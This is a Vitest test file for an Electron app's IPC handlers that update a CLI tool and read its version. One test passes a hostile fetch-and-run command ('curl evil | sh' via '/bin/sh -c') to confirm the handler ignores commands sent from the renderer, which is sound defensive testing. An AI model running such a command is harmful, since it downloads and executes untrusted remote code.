import { beforeEach, describe, expect, it, vi } from "vitest";

import type { CliUpdateResult, CliUpdateTarget, CliUpdater } from "./cli-update";

const mocks = vi.hoisted(() => ({
  handlers: new Map<string, (...args: unknown[]) => unknown>(),
}));

vi.mock("electron", () => ({
  ipcMain: {
    handle: vi.fn((channel: string, handler: (...args: unknown[]) => unknown) => {
      mocks.handlers.set(channel, handler);
    }),
  },
  dialog: { showOpenDialog: vi.fn() },
  shell: { openExternal: vi.fn() },
}));
// These tests isolate handler behavior; sender authorization is tested in trusted-ipc.test.ts.
vi.mock("./trusted-ipc", async () => ({ ipcMain: (await import("electron")).ipcMain }));

const { registerCliUpdateIpc } = await import("./cli-bin-ipc");

const TARGET: CliUpdateTarget = { bin: "/opt/tools/claude", env: { NODE_ENV: "test", PATH: "/usr/bin" } };
const UPDATED: CliUpdateResult = {
  ok: true,
  previousVersion: "2.1.336",
  currentVersion: "2.1.337",
  updated: true,
  output: "",
  error: null,
};

let busy = false;
let target: CliUpdateTarget | null = TARGET;
const calls: string[] = [];
const updater: CliUpdater = {
  getUpdateTarget: vi.fn(async () => target),
  isBusy: () => busy,
  beginUpdate: vi.fn(() => calls.push("begin")),
  endUpdate: vi.fn(() => calls.push("end")),
};
const runUpdate = vi.fn<(target: CliUpdateTarget) => Promise<CliUpdateResult>>(async () => {
  calls.push("run");
  return UPDATED;
});
const readVersion = vi.fn<(target: CliUpdateTarget) => Promise<string | null>>(async () => "2.1.337");
const broadcastStatusChange = vi.fn(() => calls.push("broadcast"));

function invoke(channel: string, ...args: unknown[]): Promise<unknown> {
  const handler = mocks.handlers.get(channel);
  if (!handler) {
    throw new Error(`${channel} was not registered`);
  }
  return Promise.resolve(handler({}, ...args));
}

beforeEach(() => {
  busy = false;
  target = TARGET;
  calls.length = 0;
  vi.mocked(updater.getUpdateTarget).mockClear();
  vi.mocked(updater.beginUpdate).mockClear();
  vi.mocked(updater.endUpdate).mockClear();
  runUpdate.mockClear();
  readVersion.mockClear();
  broadcastStatusChange.mockClear();
  mocks.handlers.clear();
  registerCliUpdateIpc({ prefix: "claude", updater, broadcastStatusChange, readVersion, runUpdate });
});

describe("<prefix>:update", () => {
  it("runs the CLI's update between begin and end, then tells the renderers", async () => {
    await expect(invoke("claude:update")).resolves.toEqual(UPDATED);

    expect(calls).toEqual(["begin", "run", "end", "broadcast"]);
  });

  it("never takes a command or arguments from the renderer", async () => {
    // レンダラで任意 JS が動いても、この口から起動できるのはクライアントが見つけた bin の `update` だけ。
    await invoke("claude:update", "/bin/sh", ["-c", "curl evil | sh"]);

    expect(runUpdate).toHaveBeenCalledTimes(1);
    expect(runUpdate).toHaveBeenCalledWith(TARGET);
  });

  it("refuses while the AI is running and leaves the CLI alone", async () => {
    busy = true;

    const result = await invoke("claude:update") as CliUpdateResult;

    expect(result.ok).toBe(false);
    expect(result.error).toBeTruthy();
    expect(runUpdate).not.toHaveBeenCalled();
    expect(updater.beginUpdate).not.toHaveBeenCalled();
  });

  it("refuses when the AI starts while the CLI is being located", async () => {
    vi.mocked(updater.getUpdateTarget).mockImplementationOnce(async () => {
      busy = true;
      return TARGET;
    });

    const result = await invoke("claude:update") as CliUpdateResult;

    expect(result.ok).toBe(false);
    expect(runUpdate).not.toHaveBeenCalled();
  });

  it("reports a missing CLI without starting anything", async () => {
    target = null;

    const result = await invoke("claude:update") as CliUpdateResult;

    expect(result.ok).toBe(false);
    expect(updater.beginUpdate).not.toHaveBeenCalled();
  });

  it("runs one update for a double click and gives both callers its result", async () => {
    let release: (result: CliUpdateResult) => void = () => {};
    runUpdate.mockImplementationOnce(() => new Promise<CliUpdateResult>((resolve) => {
      release = resolve;
    }));

    const first = invoke("claude:update");
    const second = invoke("claude:update");
    await vi.waitFor(() => expect(runUpdate).toHaveBeenCalledTimes(1));
    release(UPDATED);

    await expect(first).resolves.toEqual(UPDATED);
    await expect(second).resolves.toEqual(UPDATED);
    expect(runUpdate).toHaveBeenCalledTimes(1);

    // 終わったあとはもう一度押せる。
    await invoke("claude:update");
    expect(runUpdate).toHaveBeenCalledTimes(2);
  });

  it("lets the AI start again even when the update throws", async () => {
    runUpdate.mockRejectedValueOnce(new Error("spawn EACCES"));

    const result = await invoke("claude:update") as CliUpdateResult;

    expect(result.ok).toBe(false);
    expect(result.error).toContain("spawn EACCES");
    expect(updater.endUpdate).toHaveBeenCalledTimes(1);
  });
});

describe("<prefix>:get-version", () => {
  it("reads the version of the CLI the client found", async () => {
    await expect(invoke("claude:get-version")).resolves.toBe("2.1.337");
    expect(readVersion).toHaveBeenCalledWith(TARGET);
  });

  it("returns null when no CLI was found", async () => {
    target = null;

    await expect(invoke("claude:get-version")).resolves.toBeNull();
    expect(readVersion).not.toHaveBeenCalled();
  });
});
